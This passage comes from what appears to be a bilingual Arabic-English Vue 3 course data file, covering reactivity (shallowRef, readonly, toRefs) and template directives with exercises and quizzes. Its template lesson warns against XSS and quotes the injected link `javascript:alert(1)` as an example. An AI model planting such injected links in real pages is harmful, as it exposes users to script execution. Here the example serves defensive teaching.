            "When `ref()` holds a large nested structure—such as a 20,000-row immutable table snapshot or a third-party chart/map instance—Vue recursively converts inner objects into reactive proxies. **`shallowRef()`** eliminates that overhead by tracking only `.value` replacement (`dataset.value = nextDataset`). If an internal mutation is ever required, `triggerRef()` explicitly notifies subscribers.",
            "For architectural integrity and security (**defensive state boundaries**), exporting raw mutable refs from a shared composable lets any consumer bypass validation, invariants, or role checks. Wrapping exported state in **`readonly()`** enforces unidirectional data flow: consumers retain full reactive read access while direct writes are blocked (emitting a warning in development and failing TypeScript type checks at compile time).",
          ],
        },
        code: {
          language: "typescript",
          snippet: `import { readonly, ref, shallowRef } from "vue";

export interface TelemetryPoint {
  timestamp: number;
  latencyMs: number;
}

export function useSessionBoundary() {
  // حالة قابلة للتعديل خاصة عميقًا
  const currentRole = ref<"student" | "instructor">("student");

  // ref سطحي لدفعات ثابتة كبيرة (بلا عبء Proxy عميق)
  const telemetryBatch = shallowRef<readonly TelemetryPoint[]>([]);

  function replaceTelemetry(points: TelemetryPoint[]): void {
    // يطلق التفاعلية مرة باستبدال .value
    telemetryBatch.value = Object.freeze([...points]);
  }

  function promoteToInstructor(hasVerifiedClaim: boolean): void {
    if (!hasVerifiedClaim) return;
    currentRole.value = "instructor";
  }

  return {
    // حد دفاعي للقراءة فقط: المستهلكون لا يستطيعون كتابة currentRole.value = "instructor"
    currentRole: readonly(currentRole),
    telemetryBatch: readonly(telemetryBatch),
    replaceTelemetry,
    promoteToInstructor,
  };
}`,
          explanation: {
            ar: "تحمي `readonly()` المتغيّر `currentRole` من التعديل المباشر خارج الدالة المُتحقَّق منها `promoteToInstructor`، بينما تتفادى `shallowRef()` إنشاء آلاف الوكلاء لبيانات `telemetryBatch`.",
            en: "`readonly()` prevents external code from mutating `currentRole` outside the validated `promoteToInstructor` action, while `shallowRef()` avoids deep proxying `telemetryBatch`.",
          },
          expectedOutput:
            "Attempting `session.currentRole.value = 'instructor'` triggers a TypeScript compile error and a Vue runtime warning; calling `promoteToInstructor(true)` updates the role reactively.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "حدود الحالة الدفاعية باستخدام `readonly()`",
            en: "Defensive state boundaries with `readonly()`",
          },
          body: {
            ar: "لا تعرّض حالة الجلسة أو الأذونات أو سلة المشتريات ككائن `reactive` أو `ref` قابل للكتابة من كل مكان في التطبيق. استخدام `readonly()` عند حدود الوحدات (Module Boundaries) يمنع التعديلات الجانبية غير المقصودة وتجاوز قواعد التحقق على العميل، ويجعل مصدر كل تغيير في الحالة واضحًا وقابلًا للتدقيق. تذكّر مع ذلك أن التحقق النهائي من الصلاحيات يبقى دائمًا مسؤولية الخادم.",
            en: "Never expose session, permission, or billing state as raw mutable refs across components. Wrapping exported state with `readonly()` enforces a strict mutation boundary so every client state transition passes through audited, validated actions—while keeping authoritative authorization enforcement on the server.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "تفكيك كائن `reactive()` مباشرةً وفقدان تحديث الواجهة",
          en: "Destructuring a `reactive()` object directly and losing UI updates",
        },
        body: {
          ar: "كتابة `const { count } = reactive({ count: 0 })` تفصل `count` عن الوكيل التفاعلي، ولن يؤدي تغييرها إلى تحديث القالب. استخدم `ref()` من البداية أو مرّر الكائن عبر `toRefs()` قبل التفكيك.",
          en: "Writing `const { count } = reactive({ count: 0 })` extracts a plain untracked number, so mutating it never updates the template. Prefer `ref()` or wrap the object with `toRefs()` before destructuring.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "تعديل خصائص داخلية في `shallowRef()` وتوقع تحديث القالب تلقائيًا",
          en: "Mutating nested properties inside `shallowRef()` and expecting updates",
        },
        body: {
          ar: "تتبع `shallowRef()` فقط تغيير `.value` بالكامل. إذا كتبت `list.value.push(item)` فلن ترصد Vue التغيير؛ استبدل المصفوفة بـ `list.value = [...list.value, item]` أو استدعِ `triggerRef(list)` صراحةً.",
          en: "`shallowRef()` only tracks `.value` reassignment. Calling `list.value.push(item)` will not trigger an update; assign a new array (`list.value = [...list.value, item]`) or call `triggerRef(list)` explicitly.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: تحويل حالة `reactive` مكسورة إلى Composable آمن مع `toRefs()` و`readonly()`",
          en: "Exercise 1: Fix broken `reactive()` destructuring with `toRefs()` and `readonly()`",
        },
        prompt: {
          ar: "اكتب Composable باسم `useStudyTimer()` يدير حالتين: `seconds` (عدد الثواني) و`isRunning` (حالة التشغيل)، مع دالتين `tick()` و`reset()`، بحيث يستطيع المستدعي تفكيك الحالات بأمان دون القدرة على تعديل `seconds` مباشرةً من الخارج.",
          en: "Write a `useStudyTimer()` composable managing `seconds` and `isRunning`, plus `tick()` and `reset()` methods, so callers can safely destructure reactive state without being able to mutate `seconds` directly from outside.",
        },
        requirements: {
          ar: [
            "عرّف الحالة الداخلية باستخدام `reactive` أو `ref` مع أنواع TypeScript دقيقة.",
            "احمِ الحالة المصدَّرة باستخدام `readonly()` مع الحفاظ على التفاعلية عند التفكيك عبر `toRefs()`.",
            "اجعل `tick()` لا تزيد `seconds` إلا عندما تكون `isRunning` تساوي `true`.",
          ],
          en: [
            "Define internal state with strict TypeScript types.",
            "Protect exported state using `readonly()` while keeping destructuring reactive via `toRefs()`.",
            "Ensure `tick()` increments `seconds` only when `isRunning` is `true`.",
          ],
        },
        hint: {
          ar: "يمكنك تطبيق `toRefs(readonly(state))` لإرجاع مراجع للقراءة فقط متصلة بالكائن التفاعلي الداخلي.",
          en: "Applying `toRefs(readonly(state))` returns read-only refs linked directly to your internal reactive state.",
        },
        solution: {
          language: "typescript",
          code: `import { reactive, readonly, toRefs } from "vue";

export function useStudyTimer() {
  const state = reactive({
    seconds: 0,
    isRunning: false,
  });

  function start(): void {
    state.isRunning = true;
  }

  function pause(): void {
    state.isRunning = false;
  }

  function tick(): void {
    if (state.isRunning) {
      state.seconds += 1;
    }
  }

  function reset(): void {
    state.isRunning = false;
    state.seconds = 0;
  }

  return {
    ...toRefs(readonly(state)),
    start,
    pause,
    tick,
    reset,
  };
}`,
          explanation: {
            ar: "الدمج بين `readonly(state)` و`toRefs(...)` يسمح للمستدعي بكتابة `const { seconds, isRunning, start, tick } = useStudyTimer()` مع بقاء القيم تفاعلية ومحمية من الكتابة المباشرة.",
            en: "Combining `readonly(state)` with `toRefs(...)` lets callers destructure `{ seconds, isRunning, start, tick }` while keeping every ref reactive and read-only.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: إدارة لقطة بيانات كبيرة عبر `shallowRef()`",
          en: "Exercise 2: Manage a large dataset snapshot with `shallowRef()`",
        },
        prompt: {
          ar: "أنشئ مكوّن SFC يعرض عدد السجلات في مصفوفة نتائج اختبارات ضخمة باستخدام `shallowRef<ExamRecord[]>([])`، ويدعم إضافة دفعة جديدة باستبدال `.value` بطريقة غير معدِّلة (Immutable Update).",
          en: "Create an SFC that tracks a large array of exam records using `shallowRef<ExamRecord[]>([])` and supports loading a new batch via immutable `.value` replacement.",
        },
        requirements: {
          ar: [
            "استخدم `shallowRef<ExamRecord[]>([])` بدل `ref()` لتفادي التغليف العميق لكل عنصر.",
            "أضف دالة `appendBatch(batch: ExamRecord[])` تستبدل `records.value` بمصفوفة جديدة.",
            "اعرض العدد الإجمالي للسجلات وآخر درجة مضافة في `<template>`.",
          ],
          en: [
            "Use `shallowRef<ExamRecord[]>([])` instead of deep `ref()` to avoid recursive proxying.",
            "Implement `appendBatch(batch: ExamRecord[])` by replacing `records.value` with a fresh array.",
            "Render the total record count and the latest score in `<template>`.",
          ],
        },
        hint: {
          ar: "استخدم عامل النشر `records.value = [...records.value, ...batch]` لتحفيز تحديث `shallowRef`.",
          en: "Use spread syntax `records.value = [...records.value, ...batch]` to trigger the `shallowRef` update.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { shallowRef } from "vue";

interface ExamRecord {
  id: number;
  score: number;
}

const records = shallowRef<ExamRecord[]>([]);

function appendBatch(batch: ExamRecord[]): void {
  records.value = [...records.value, ...batch];
}

function loadSampleBatch(): void {
  const startId = records.value.length + 1;
  appendBatch([
    { id: startId, score: 88 },
    { id: startId + 1, score: 94 },
  ]);
}
</script>

<template>
  <section class="batch-panel">
    <p>Total records: {{ records.length }}</p>
    <p v-if="records.length > 0">
      Latest score: {{ records[records.length - 1]?.score }}
    </p>
    <button type="button" @click="loadSampleBatch">Load Batch</button>
  </section>
</template>`,
          explanation: {
            ar: "بفضل `shallowRef()` لا تنشئ Vue وكلاء `Proxy` لكل كائن `ExamRecord`، ويكفي استبدال المرجع `records.value` لتحديث الواجهة بكفاءة عالية.",
            en: "`shallowRef()` avoids wrapping each `ExamRecord` in a `Proxy`, and replacing `records.value` triggers a single efficient UI update.",
          },
        },
      },
    ],
    takeawaysAr: [
      "تعتمد تفاعلية Vue 3 على `Proxy` لاعتراض القراءة (`track`) والكتابة (`trigger`) وتجميع التحديثات في دورة Microtask واحدة.",
      "اعتمد `ref()` كخيار افتراضي: يتعامل مع جميع الأنواع، يقبل استبدال `.value` بالكامل، ويُفك تغليفه تلقائيًا على المستوى الأعلى في القالب.",
      "تجنّب إعادة إسناد كائن `reactive()` أو تفكيك خصائصه الأولية مباشرةً؛ استخدم `toRefs()` عند الحاجة للتفكيك.",
      "استخدم `shallowRef()` مع الهياكل الضخمة أو كائنات المكتبات الخارجية لتفادي تكلفة التغليف العميق.",
      "غلّف الحالة المشتركة بـ `readonly()` عند حدود الوحدات لمنع التعديلات المباشرة غير المتحكّم بها.",
    ],
    takeawaysEn: [
      "Vue 3 reactivity relies on ES `Proxy` traps (`track` on read, `trigger` on write) with microtask update batching.",
      "Default to `ref()`: it works with all types, supports full `.value` replacement, and auto-unwraps at top level in templates.",
      "Avoid reassigning `reactive()` variables or destructuring primitives directly; use `toRefs()` when destructuring is required.",
      "Use `shallowRef()` for large immutable snapshots or external class instances to skip deep proxying.",
      "Wrap shared state with `readonly()` at module boundaries to enforce validated mutation flows.",
    ],
    glossary: [
      {
        term: "ES `Proxy`",
        definition: {
          ar: "كائن قياسي في JavaScript يغلّف كائنًا آخر لاعتراض عمليات مثل القراءة والكتابة والحذف، وهو أساس نظام التفاعلية في Vue 3.",
          en: "A built-in JavaScript object wrapper that intercepts operations like property get, set, and delete—powering Vue 3's reactivity engine.",
        },
      },
      {
        term: "`ref()`",
        definition: {
          ar: "دالة تنشئ مرجعًا تفاعليًا قابلًا للتعديل عبر الخاصية `.value` يعمل مع القيم الأولية والكائنات على حد سواء.",
          en: "A reactivity API that returns a mutable wrapper object with a reactive `.value` property supporting both primitives and objects.",
        },
      },
      {
        term: "`toRefs()`",
        definition: {
          ar: "دالة تحوّل جميع خصائص كائن `reactive` إلى كائن عادي يحتوي على `ref` لكل خاصية مع إبقائها متزامنة ثنائيًا مع المصدر.",
          en: "A utility converting every property of a `reactive` object into a linked `ref` so destructuring preserves reactivity.",
        },
      },
      {
        term: "`shallowRef()`",
        definition: {
          ar: "نسخة سطحية من `ref()` لا تتبّع سوى إعادة إسناد `.value` دون تحويل الكائنات المتداخلة إلى وكلاء عميقين.",
          en: "A shallow variant of `ref()` that tracks only `.value` reassignment without deeply proxying nested properties.",
        },
      },
      {
        term: "`readonly()`",
        definition: {
          ar: "دالة تعيد وكيلًا للقراءة فقط فوق كائن أو `ref` تفاعلي لمنع التعديلات المباشرة مع الإبقاء على التتبع التفاعلي.",
          en: "A utility returning a deeply read-only reactive proxy that blocks direct writes while keeping reactive reads intact.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { reactive, readonly, ref, shallowRef, toRefs } from "vue";

interface ActivityEntry {
  id: number;
  label: string;
}

// 1. بدائي تفاعلي افتراضي عبر ref()
const streakDays = ref<number>(3);

// 2. حالة مجمعة عبر reactive() + تفكيك آمن بـtoRefs()
const learnerState = reactive({
  level: 1,
  xp: 120,
});
const { level, xp } = toRefs(learnerState);

// 3. قائمة كبيرة/ثابتة بـshallowRef()
const recentLog = shallowRef<readonly ActivityEntry[]>([
  { id: 1, label: "Completed SFC lesson" },
]);

// 4. عرض دفاعي للقراءة فقط مكشوف لمستهلكي أبناء/خارجيين
const readonlyLearner = readonly(learnerState);

function awardXp(points: number): void {
  if (points <= 0) return;
  xp.value += points;
  if (xp.value >= level.value * 200) {
    level.value += 1;
  }
  recentLog.value = [
    ...recentLog.value,
    { id: recentLog.value.length + 1, label: \`Earned \${points} XP\` },
  ];
}
</script>

<template>
  <section class="reactivity-demo">
    <h2>Level {{ readonlyLearner.level }} — {{ readonlyLearner.xp }} XP</h2>
    <p>Daily streak: {{ streakDays }} days</p>
    <button type="button" @click="awardXp(50)">Complete Exercise (+50 XP)</button>
    <button type="button" @click="streakDays++">Log Today</button>
    <ul>
      <li v-for="entry in recentLog" :key="entry.id">{{ entry.label }}</li>
    </ul>
  </section>
</template>`,
    quiz: [
      {
        questionAr:
          "لماذا تفقد التفاعلية عند كتابة `const { count } = reactive({ count: 0 })` ثم تعديل `count`؟",
        questionEn:
          "Why is reactivity lost when writing `const { count } = reactive({ count: 0 })` and mutating `count`?",
        optionsAr: [
          "لأن `reactive()` لا تدعم الأرقام داخل الكائنات أبدًا",
          "لأن تفكيك قيمة أولية ينسخ الرقم إلى متغيّر محلي منفصل عن فخاخ `Proxy`",
          "لأن Vue 3 تمنع استخدام `const` مع التفاعلية",
          "لأن `reactive()` لا تعمل إلا داخل `<template>`",
        ],
        optionsEn: [
          "Because `reactive()` cannot hold numbers inside objects",
          "Because destructuring a primitive copies the raw number into a local variable disconnected from the `Proxy` traps",
          "Because Vue 3 forbids `const` declarations for reactive state",
          "Because `reactive()` only works inside `<template>`",
        ],
        answer: 1,
        explanationAr:
          "عند التفكيك تحصل على قيمة رقمية عادية وليست مرجعًا يمر عبر فخ `get`/`set` في الوكيل، لذا يجب استخدام `toRefs()` أو `ref()`.",
        explanationEn:
          "Destructuring extracts a plain number detached from the Proxy's `get`/`set` traps; use `toRefs()` or `ref()` to retain reactivity.",
      },
      {
        questionAr:
          "متى لا تُفكّ Vue تغليف كائن `ref` تلقائيًا؟",
        questionEn:
          "In which situation does Vue NOT automatically unwrap a `ref`?",
        optionsAr: [
          "عند استخدام `ref` معرّف على المستوى الأعلى مباشرةً في `<template>`",
          "عند الوصول إلى `ref` مخزّن كخاصية مباشرة داخل كائن `reactive()`",
          "عند الوصول إلى `ref` مخزّن كعنصر داخل مصفوفة `reactive([ref(10)])` أو داخل `Map`",
          "عند استخدام `ref` مع قيم نصية (`string`)",
        ],
        optionsEn: [
          "When accessing a top-level `ref` directly inside `<template>`",
          "When accessing a `ref` stored as a direct property of a `reactive()` object",
          "When accessing a `ref` stored as an element of a `reactive([ref(10)])` array or a `Map`",
          "When the `ref` holds a `string` value",
        ],
        answer: 2,
        explanationAr:
          "لا يتم فك التغليف التلقائي للعناصر المخزّنة داخل المصفوفات أو المجموعات مثل `Map` و`Set` داخل `reactive`، لذا يلزم كتابة `.value`.",
        explanationEn:
          "Refs inside reactive arrays or native collections (`Map`, `Set`) are not auto-unwrapped, so you must still access `.value`.",
      },
      {
        questionAr:
          "ما الاستخدام الأمثل لدالة `shallowRef()`؟",
        questionEn:
          "What is the ideal use case for `shallowRef()`?",
        optionsAr: [
          "تخزين مصفوفة ضخمة أو كائن مكتبة خارجية حيث يكفي تتبّع استبدال `.value` دون تغليف عميق",
          "منع تعديل القيمة نهائيًا في وقت الترجمة والتشغيل",
          "تحويل خصائص كائن `reactive` إلى مراجع منفصلة للتفكيك",
          "تعطيل التحديث التلقائي للقالب عند أي تغيير",
        ],
        optionsEn: [
          "Storing a large immutable dataset or external library instance where tracking `.value` replacement avoids deep Proxy overhead",
          "Making an object completely immutable at compile time and runtime",
          "Converting properties of a `reactive` object into destructurable refs",
          "Permanently disabling template re-renders on any change",
        ],
        answer: 0,
        explanationAr:
          "تتجنّب `shallowRef()` المرور العودي لإنشاء `Proxy` لكل حقل متداخل، ولا تفعّل التحديث إلا عند إسناد قيمة جديدة إلى `.value`.",
        explanationEn:
          "`shallowRef()` skips deep recursive proxying and triggers reactivity only when `.value` itself is replaced.",
      },
      {
        questionAr:
          "ما الغرض الهندسي والأمني من تغليف الحالة المصدَّرة من Composable باستخدام `readonly()`؟",
        questionEn:
          "What is the architectural and security benefit of wrapping state exported from a composable with `readonly()`?",
        optionsAr: [
          "تشفير البيانات قبل إرسالها إلى قاعدة البيانات",
          "فرض حدود حالة دفاعية تمنع المكوّنات المستهلِكة من تعديل الحالة مباشرةً خارج الدوال المتحكَّم بها",
          "تحويل الكائن إلى قيمة أولية غير تفاعلية",
          "تسريع تنزيل حزمة JavaScript من الشبكة",
        ],
        optionsEn: [
          "Encrypting state before sending it to the database",
          "Enforcing a defensive state boundary that prevents consumers from mutating state directly outside controlled action methods",
          "Converting the object into a non-reactive primitive",
          "Reducing the network download size of the JavaScript bundle",
        ],
        answer: 1,
        explanationAr:
          "تُبقي `readonly()` القراءة تفاعلية بالكامل لكنها تمنع الكتابة المباشرة، مما يحفظ ثوابت الحالة ويجعل كل تعديل يمر عبر دوال واضحة ومحقَّقة.",
        explanationEn:
          "`readonly()` preserves reactive reads while blocking direct writes, ensuring all mutations flow through explicit, validated methods.",
      },
    ],
  },
  {
    slug: "vue-template-directives-vmodel",
    titleAr: "صياغة القوالب والتوجيهات و`v-model`",
    titleEn: "Template syntax, directives, and `v-model`",
    summaryAr:
      "إتقان صياغة قوالب Vue 3: التضمين النصي `{{ }}`، ربط السمات `v-bind` (`:`) والاختصار المتطابق للاسم في Vue 3.4+، الاستماع للأحداث `v-on` (`@`) ومعدِّلات الأحداث، التصيير الشرطي (`v-if` مقابل `v-show`)، تصيير القوائم `v-for` بأهمية `:key` الفريد والمستقر، والربط ثنائي الاتجاه `v-model` ومعدِّلاته مع ماكرو `defineModel()`، إضافةً إلى أمان القوالب ضد XSS وحقن روابط `javascript:`.",
    summaryEn:
      "Mastering Vue 3 template syntax: mustache interpolation `{{ }}`, `v-bind` (`:`) and Vue 3.4+ same-name shorthand, `v-on` (`@`) with event/key modifiers, conditional rendering (`v-if` vs `v-show`), list rendering with `v-for` and stable unique `:key`, two-way binding with `v-model` modifiers and `defineModel()`, plus XSS defense and validating dynamic `:href` URLs against `javascript:` injection.",
    duration: "105 دقيقة",
    source: "https://vuejs.org/guide/essentials/template-syntax.html",
    prerequisitesAr: [
      "فهم `<script setup lang=\"ts\">` و`ref()` و`reactive()` من الدرسين السابقين.",
      "معرفة عناصر نماذج HTML وأحداث DOM مثل `submit` و`input` و`click`.",
    ],
    prerequisitesEn: [
      "Solid understanding of `<script setup lang=\"ts\">`, `ref()`, and `reactive()` from the previous lessons.",
      "Familiarity with HTML form controls and DOM events (`submit`, `input`, `click`).",
    ],
    objectivesAr: [
      "تطبيق ربط السمات `v-bind` (`:`) والأصناف والأنماط الديناميكية مع اختصار الاسم المتطابق في Vue 3.4+.",
      "إدارة تفاعلات المستخدم باستخدام `v-on` (`@`) ومعدِّلات الأحداث والمفاتيح مثل `.prevent` و`.stop` و`.enter`.",
      "المفاضلة الهندسية بين `v-if` و`v-show` وتصيير القوائم بـ `v-for` مع `:key` مستقر وفريد دون دمجه مع `v-if` على نفس العنصر.",
      "استخدام `v-model` ومعدِّلاته (`.trim` و`.number` و`.lazy`) وبناء مكوّنات نماذج قابلة لإعادة الاستخدام عبر `defineModel()`.",
      "تأمين القوالب ضد ثغرات XSS وحقن روابط `javascript:` في `:href` و`:src`.",
    ],
    objectivesEn: [
      "Apply dynamic attribute, class, and style bindings using `v-bind` (`:`) and Vue 3.4+ same-name shorthand.",
      "Handle user interactions cleanly using `v-on` (`@`) along with event and key modifiers (`.prevent`, `.stop`, `.enter`).",
      "Choose accurately between `v-if` and `v-show`, and render lists via `v-for` with stable unique `:key` values without mixing `v-if` on the same element.",
      "Use `v-model` modifiers (`.trim`, `.number`, `.lazy`) and author reusable form components with `defineModel()`.",
      "Harden templates against XSS by relying on HTML escaping and validating dynamic `:href` / `:src` URLs against `javascript:` injection.",
    ],
    explanationAr: [
      "تعتمد قوالب Vue 3 على صيغة HTML صالحة تمامًا يُعزّزها نظام **التوجيهات (Directives)** التي تبدأ بالسابقة `v-`. يوفّر هذا النهج قابلية قراءة فورية لأي مطوّر ويب، ويسمح لمُصرّف Vue بتحليل القالب ساكنًا وتوليد شيفرة تصيير محسّنة. لربط البيانات النصية نستخدم `{{ expression }}`، ولربط سمات HTML ديناميكيًا نستخدم `v-bind:attr` أو اختصاره `:attr`، ومع Vue 3.4+ يمكن اختصار `:disabled=\"disabled\"` إلى `:disabled` فقط عندما يتطابق اسم السمة مع اسم المتغيّر.",
      "للتعامل مع تفاعلات المستخدم يوفّر Vue التوجيه `v-on:event` أو اختصاره `@event` مع **معدِّلات الأحداث (Event Modifiers)** التصريحية مثل `@submit.prevent` لمنع إعادة تحميل الصفحة و`@click.stop` لإيقاف انتشار الحدث و`@keyup.enter` للاستجابة لمفتاح الإدخال. تفصل هذه المعدِّلات منطق الأعمال النقي داخل الدوال عن تفاصيل DOM الروتينية مثل استدعاء `event.preventDefault()` يدويًا في كل معالج.",
      "في التحكم بالبنية، يميّز Vue بوضوح بين **`v-if`** الذي ينشئ العقدة أو يدمرها كليًا من DOM (بما في ذلك دورة حياة المكوّنات بداخلها) وبين **`v-show`** الذي يُبقي العنصر في DOM ويبدّل خاصية CSS `display: none`. وعند تكرار العناصر عبر **`v-for`**، يُعدّ تزويد `:key` فريد ومستقر (مثل معرّف قاعدة البيانات `item.id`) شرطًا أساسيًا لخوارزمية المقارنة كي لا تخلط Vue حالة الحقول الداخلية للمكوّنات عند الفرز أو الحذف.",
      "أما في النماذج، فيجمع التوجيه **`v-model`** بين ربط القيمة والاستماع للتغيير في سطر واحد مع معدِّلات عملية مثل `.trim` و`.number` و`.lazy`. وفي المكوّنات المخصّصة، استقرّ الماكرو **`defineModel()`** بدءًا من Vue 3.4 ليحل محل النمط المطوّل القديم (`modelValue` و`update:modelValue`). وعلى الصعيد الأمني، تذكّر أن تهريب `{{ }}` لا يكفي وحده إن ربطت رابطًا أدخله المستخدم بـ `:href` دون التحقق من البروتوكول، إذ قد يُحقن رابط `javascript:alert(1)` يعمل فور النقر عليه.",
    ],
    explanationEn: [
      "Vue 3 templates build directly on valid HTML augmented with **`v-` directives**. This keeps markup immediately readable and statically analyzable for the compiler. Text content uses mustache interpolation `{{ expression }}`, while dynamic HTML attributes use `v-bind:attr` (shorthand `:attr`). Since Vue 3.4+, when the attribute name matches the binding identifier, you can use same-name shorthand (`:id` instead of `:id=\"id\"`).",
      "User interaction flows through `v-on:event` (shorthand `@event`) paired with declarative **event and key modifiers** such as `@submit.prevent`, `@click.stop`, and `@keyup.enter`. Modifiers keep your TypeScript handler functions focused on domain logic instead of repeating boilerplate `event.preventDefault()` or `event.stopPropagation()` calls.",
      "For structural control, Vue distinguishes **`v-if`**—which lazily mounts and destroys DOM nodes and child component state—from **`v-show`**, which always renders the element and toggles `display: none`. When iterating with **`v-for`**, supplying a stable, unique `:key` (such as a record's `id`) is essential so Vue's patch algorithm tracks component identity accurately during sorting, insertion, or deletion.",
      "For form inputs, **`v-model`** synchronizes state two-way and supports `.trim`, `.number`, and `.lazy` modifiers. On custom components, the **`defineModel()`** macro (stable since Vue 3.4) replaces verbose `modelValue` prop and `update:modelValue` emit boilerplate. Security-wise, remember that `{{ }}` escapes text content, but binding an unvalidated user URL to `:href` still permits `javascript:` URI execution unless you enforce a strict protocol allowlist.",
    ],
    sections: [
      {
        title: {
          ar: "التضمين النصي `{{ }}` وربط السمات `:` والاستماع للأحداث `@`",
          en: "Interpolation `{{ }}`, `v-bind` (`:`), and `v-on` (`@`) with modifiers",
        },
        paragraphs: {
          ar: [
            "يقبل التضمين `{{ }}` أي تعبير JavaScript واحد يُعيد قيمة (مثل استدعاء دالة منسِّقة أو تعبير ثلاثي)، لكنه لا يقبل جمل التحكم مثل `if` أو تعريفات المتغيرات. أما لربط سمات HTML مثل `id` و`disabled` و`aria-expanded` فنستخدم `:`، حيث تُزيل Vue السمات المنطقية مثل `:disabled=\"false\"` من DOM تلقائيًا بدل كتابة `disabled=\"false\"`.",
            "يتميّز ربط `:class` و`:style` في Vue بدعم الكائنات والمصفوفات؛ فتكتب `:class=\"{ active: isActive, 'has-error': hasError }\"` دون تجميع سلاسل نصية يدويًا. ومع `@submit.prevent` و`@keyup.esc` تصبح معالجات الأحداث نظيفة ومتسقة وقابلة لإعادة الاستخدام.",
          ],
          en: [
            "Mustache interpolation `{{ }}` accepts any single JavaScript expression (such as formatting helpers or ternaries) rather than statements. Dynamic attributes use `:`, and Vue handles boolean attributes intelligently—binding `:disabled=\"isSubmitting\"` omits the `disabled` attribute completely when false.",
            "Vue adds specialized object and array syntax for `:class` and `:style` (e.g., `:class=\"{ active: isActive, 'has-error': hasError }\"`). Combining `@submit.prevent` or `@keydown.esc` keeps DOM plumbing in the template and domain logic clean in `<script setup>`.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { ref } from "vue";

const inputId = "quick-note";
const noteText = ref("");
const isSaving = ref(false);
const lastSaved = ref<string | null>(null);

function saveNote(): void {
  const cleaned = noteText.value.trim();
  if (!cleaned) return;
  isSaving.value = true;
  lastSaved.value = cleaned;
  noteText.value = "";
  isSaving.value = false;
}

function clearInput(): void {
  noteText.value = "";
}
</script>

<template>
  <!-- .prevent ينادي event.preventDefault() تلقائيًا -->
  <form class="note-form" @submit.prevent="saveNote">
    <!-- اختصار نفس الاسم Vue 3.4+: :for="inputId" و:id="inputId" -->
    <label :for="inputId">Quick Note</label>
    <input
      :id="inputId"
      v-model.trim="noteText"
      type="text"
      placeholder="Press Enter to save, Esc to clear"
      @keyup.esc="clearInput"
    />
    <button
      type="submit"
      :disabled="isSaving || noteText.length === 0"
      :class="{ 'btn-busy': isSaving }"
    >
      {{ isSaving ? "Saving..." : "Save Note" }}
    </button>
    <p v-if="lastSaved">Saved: {{ lastSaved }}</p>
  </form>
</template>`,
          explanation: {
            ar: "يمنع `@submit.prevent` إعادة تحميل الصفحة، ويعطّل `:disabled` الزر عند فراغ النص، ويمسح `@keyup.esc` الحقل بضغطة مفتاح واحدة.",
            en: "`@submit.prevent` stops full-page reload, `:disabled` toggles the submit button reactively, and `@keyup.esc` clears the input on Escape.",
          },
          expectedOutput:
            "Typing a note enables the Save button; submitting displays 'Saved: <note>' without reloading, and pressing Escape clears the input.",
        },
      },
      {
        title: {
          ar: "التصيير الشرطي (`v-if` مقابل `v-show`) وتصيير القوائم `v-for` مع `:key`",
          en: "Conditional rendering (`v-if` vs `v-show`) and `v-for` with stable `:key`",
        },
        paragraphs: {
          ar: [
            "يُعدّ **`v-if`** «كسولًا» (Lazy): إذا كان الشرط `false` عند التحميل الأول، فلا يُنشأ المكوّن أصلًا؛ وعند تحوّله بين `true` و`false` تُدمَّر شجرة DOM وحالة المكوّنات الداخلية ثم يُعاد إنشاؤها. أما **`v-show`** فيُصيّر العنصر دائمًا ويبدّل `style=\"display: none\"` فقط؛ لذا يناسب العناصر التي تتبدّل بكثرة مثل التبويبات واللوحات القابلة للطي، لكنه لا يعمل على وسم `<template>` ولا مع `v-else`.",
            "عند استخدام **`v-for`**، تُلزمنا قواعد Vue 3 بأمرين جوهريين: أولًا، تمرير `:key` فريد ومستقر (مثل `task.id` وليس فهرس المصفوفة `index` في القوائم القابلة للتعديل أو الترتيب) كي لا تنتقل حالة `<input>` الداخلية لعنصر آخر عند الحذف. ثانيًا، **لا تضع `v-if` و`v-for` على العنصر نفسه**؛ لأن `v-if` في Vue 3 له أولوية أعلى من `v-for`، فلا يكون متغيّر الحلقة (`item`) معرَّفًا داخل شرط `v-if`! الحل النظيف هو تصفية القائمة مسبقًا عبر `computed` أو لف العنصر داخل `<template v-for>`. ",
          ],
          en: [
            "**`v-if`** is lazy: if initially `false`, nothing is mounted until the condition becomes `true`, and toggling destroys and recreates DOM nodes and child component state. **`v-show`** always mounts the element and simply toggles CSS `display: none`, making it faster for frequent visibility switches (though it cannot be used on `<template>` or paired with `v-else`).",
            "When iterating with **`v-for`**, follow two strict rules: first, provide a unique, stable `:key` (such as `task.id`, never the array `index` for mutable or reorderable lists) so Vue preserves DOM and component identity accurately. Second, **never place `v-if` and `v-for` on the same element**: in Vue 3, `v-if` has higher precedence than `v-for`, meaning the loop variable is out of scope inside `v-if`. Filter the list in a `computed` property or wrap with `<template v-for>` instead.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed, ref } from "vue";

interface TaskItem {
  id: string;
  title: string;
  completed: boolean;
}

const showCompleted = ref(false);
const showHelpTip = ref(false);
const tasks = ref<TaskItem[]>([
  { id: "t-101", title: "Read Vue template guide", completed: true },
  { id: "t-102", title: "Practice defineModel()", completed: false },
  { id: "t-103", title: "Audit :href bindings", completed: false },
]);

// رشّح في computed بدل وضع v-if + v-for على نفس <li>
const visibleTasks = computed(() =>
  showCompleted.value ? tasks.value : tasks.value.filter((t) => !t.completed),
);
</script>

<template>
  <section>
    <button type="button" @click="showHelpTip = !showHelpTip">
      Toggle Help
    </button>
    <!-- تبديل متكرر لتلميح ثابت خفيف -> v-show -->
    <p v-show="showHelpTip" class="hint">
      Click any task checkbox to update its status.
    </p>

    <label>
      <input v-model="showCompleted" type="checkbox" />
      Show completed tasks
    </label>

    <ul v-if="visibleTasks.length > 0">
      <!-- معرّف فريد مستقر كـ:key (أبدًا فهرس لقوائم قابلة للترشيح) -->
      <li v-for="task in visibleTasks" :key="task.id">
        <label>
          <input v-model="task.completed" type="checkbox" />
          {{ task.title }}
        </label>
      </li>
    </ul>
    <p v-else>All tasks are complete!</p>
  </section>
</template>`,
